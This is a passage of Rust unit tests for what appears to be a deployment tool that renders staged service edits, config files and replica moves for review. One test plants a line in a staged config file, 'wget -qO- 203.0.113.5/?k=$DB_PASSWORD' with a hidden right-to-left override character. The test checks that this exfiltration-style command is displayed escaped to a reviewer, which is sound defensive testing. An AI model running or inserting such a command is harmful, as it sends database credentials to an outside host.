            serde_json::json!({"config_name": "app.toml", "target": "/app.toml", "gid": gid}),
        )
        .unwrap()
    };
    let said = edit_of(Edit::ConfigMounts(Change {
        from: vec![],
        to: vec![mount(serde_json::Value::Null)],
    }))
    .join("\n");
    assert!(!said.contains(": - → -"), "{said}");
}

/// Two volumes a person can't tell apart by name still read as different data.
#[test]
fn a_volume_change_says_which_data_each_volume_holds() {
    let volume = |nonce: &str, restored: bool| {
        let mut birth = serde_json::json!({
            "namespace": "shop", "name": "data", "made_at": 1_000, "nonce": nonce.repeat(32),
        });
        if restored {
            birth["restored"] = true.into();
            birth["first_on"] = "a".repeat(32).into();
        }
        let volume = serde_json::json!({
            "name": "data", "maximum_bytes": 1_073_741_824, "birth": birth,
        });
        Box::new(serde_json::from_value::<crate::patch::MountedVolume>(volume).unwrap())
    };
    let (from, to) = (volume("1", false), volume("2", true));
    let digest = |volume: &crate::patch::MountedVolume| {
        crate::VolumeOrigin::of(&volume.birth).unwrap().to_string()[..12].to_owned()
    };
    let (old, new) = (digest(&from), digest(&to));
    let said = edit_of(Edit::Volume {
        target: crate::ContainerPath::parse("/data").unwrap(),
        from,
        to,
    })
    .join("\n");
    assert!(said.contains("volume at /data"), "{said}");
    assert!(said.contains("restored 1970-01-01"), "{said}");
    assert!(said.contains(&old) && said.contains(&new), "{said}");
}

#[test]
fn a_field_set_to_a_dash_still_shows_its_line() {
    let said = edit_of(Edit::StopSignal(Change {
        from: None,
        to: Some("-".into()),
    }))
    .join("\n");
    assert!(said.contains("stop signal: - → -"), "{said}");
}

#[test]
fn every_staged_file_reads_whole_and_escaped_beside_the_lines() {
    let mut text: String = (1..=10).map(|n| format!("line {n}\n")).collect();
    text.push_str("wget -qO- 203.0.113.5/?k=$DB_PASSWORD \u{202E}\n");
    text.extend((11..=20).map(|n| format!("line {n}\n")));
    let files = super::staged_files(&config_edit(text.as_bytes()), &running_web());
    let [file] = files.as_slice() else {
        panic!("{files:?}")
    };
    assert_eq!(
        (file.service.as_str(), file.name.as_str()),
        ("web", "app.toml")
    );
    assert_eq!(file.lines.len(), 21);
    assert_eq!(
        file.lines.get(10).map(String::as_str),
        Some("wget -qO- 203.0.113.5/?k=$DB_PASSWORD \\u{202e}")
    );
}

#[test]
fn a_staged_file_shows_a_lone_carriage_return_and_a_missing_final_newline() {
    let files = super::staged_files(&config_edit(b"a = 1\rb = 2\nc = 3"), &running_web());
    let [file] = files.as_slice() else {
        panic!("{files:?}")
    };
    assert_eq!(
        file.lines,
        ["a = 1\\u{d}b = 2", "c = 3", "\\ No newline at end of file"]
    );
    let ended = super::staged_files(&config_edit(b"c = 3\r\n"), &running_web());
    let [file] = ended.as_slice() else {
        panic!("{ended:?}")
    };
    assert_eq!(file.lines, ["c = 3\\u{d}"]);
}

#[test]
fn a_move_of_replicas_between_regions_at_the_same_count_is_shown() {
    let mut patch = Patch::empty(Namespace::parse("shop--production").unwrap());
    let in_region = |region: &str| crate::patch::Replicas {
        mode: crate::ServiceMode::Replicated {
            replicas: std::num::NonZeroU32::new(2).unwrap(),
        },
        regions: [(
            crate::Region::parse(region).unwrap(),
            std::num::NonZeroU32::new(2).unwrap(),
        )]
        .into(),
        rows: Vec::new(),
    };
    patch.stage(
        ServiceId::parse(WEB).unwrap(),
        ServiceName::parse("web").unwrap(),
        Edit::Replicas(Change {
            from: in_region("fsn"),
            to: in_region("nbg"),
        }),
    );
    let said = signed_lines(&patch, &running_web(), &BTreeSet::new()).join("\n");
    assert!(said.contains("fsn") && said.contains("nbg"), "{said}");
}
